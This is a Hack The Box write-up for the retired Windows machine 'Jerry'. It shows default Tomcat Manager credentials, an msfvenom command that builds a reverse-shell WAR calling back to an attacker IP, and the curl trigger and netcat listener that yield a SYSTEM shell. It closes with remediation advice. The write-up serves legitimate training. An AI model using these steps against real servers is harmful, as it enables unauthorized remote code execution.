# Hack The Box — Jerry

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows
**Target IP:** 10.10.10.95
**Skills:** Apache Tomcat Manager default-credential access, malicious WAR-file deployment for remote code execution
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Jerry is a single-step box built entirely around one well-known misconfiguration: an Apache Tomcat server left with its default Manager application credentials in place. Because the Tomcat Manager's intended purpose is deploying Java web applications, authenticated access to it is functionally equivalent to remote code execution — no further exploitation or privilege escalation is needed, since Tomcat itself runs with SYSTEM-level privileges on this box.

## Enumeration

### Nmap
Only one port is open:

| Port | Service |
|------|---------|
| 8080 | Apache Tomcat |

### Web enumeration
Visiting port 8080 shows the stock Apache Tomcat welcome page. From here, the **Manager App** link leads to `/manager/html`, which prompts for HTTP Basic authentication. Rather than brute-forcing broadly, a known list of **default Tomcat credentials** (a well-documented, publicly maintained set from Tomcat's own default `tomcat-users.xml` examples and common deployment guides) is tried directly:
```
tomcat : s3cret
```
This succeeds, granting full access to the Tomcat Web Application Manager dashboard.

## Initial Access

**Technique: Malicious WAR file deployment via the Tomcat Manager**

The Tomcat Manager application's entire purpose is to let an authenticated administrator deploy, undeploy, and manage Java web applications packaged as **WAR (Web Application Archive)** files — a ZIP-format container holding compiled Java classes, JSPs, static resources, and a `WEB-INF/web.xml` descriptor that defines the application's structure. Because Tomcat executes whatever Java/JSP code a deployed WAR contains, authenticated Manager access is a direct, intended path to code execution — there's no separate vulnerability to chain, since this is exactly what the feature is designed to do, just without the usual assumption that only trusted administrators would ever reach it.

A WAR file containing a reverse-shell payload is generated with `msfvenom`, targeting the Java/JSP platform Tomcat runs on:
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.15.83 LPORT=9002 -f war > rev_shell-9002.war
```
Before uploading, the archive's internal structure is inspected to determine the exact name of the JSP page that will need to be requested to trigger execution once deployed (Tomcat deploys the WAR's contents under a path derived from the file name, but the actual payload page inside it has its own generated/specific filename):
```bash
unzip -l rev_shell-9002.war
```
The WAR is then uploaded through the Manager's **"WAR file to deploy"** form, which automatically unpacks and deploys it as a new web application. With the JSP page's name known from the archive listing, requesting it directly triggers the embedded payload:
```bash
curl http://10.10.10.95:8080/rev_shell-9002/ppaejmsg.jsp
```
```bash
nc -lnvp 9002
```
Because the Tomcat service on this box runs under the **SYSTEM** account rather than a restricted service user, the resulting shell lands with full SYSTEM privileges immediately — both the user and root flags are retrievable from the same session with no further privilege escalation required.

User flag: `[REDACTED]`
Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Default Tomcat Manager credentials left in place | `tomcat:s3cret` (a well-known default/example credential pair) was never changed after installation | Change or remove default credentials immediately after installing Tomcat; disable the Manager application entirely in production if it isn't actively needed |
| Tomcat service running as SYSTEM | No privilege separation between the web application server and the highest level of OS privilege | Run Tomcat (and any network-facing service) under a dedicated, least-privilege service account rather than SYSTEM/root |
| Manager application reachable without network-level restriction | Manager interface was accessible from the same network as the public-facing service with no additional access control | Restrict Manager application access to trusted management IP ranges only (via `RemoteAddrValve` or equivalent), never expose it alongside the public application |

## Tools Used
- Nmap
- Default-credential wordlists (Tomcat Manager)
- msfvenom
- unzip / jar (WAR archive inspection)
- curl
- Netcat
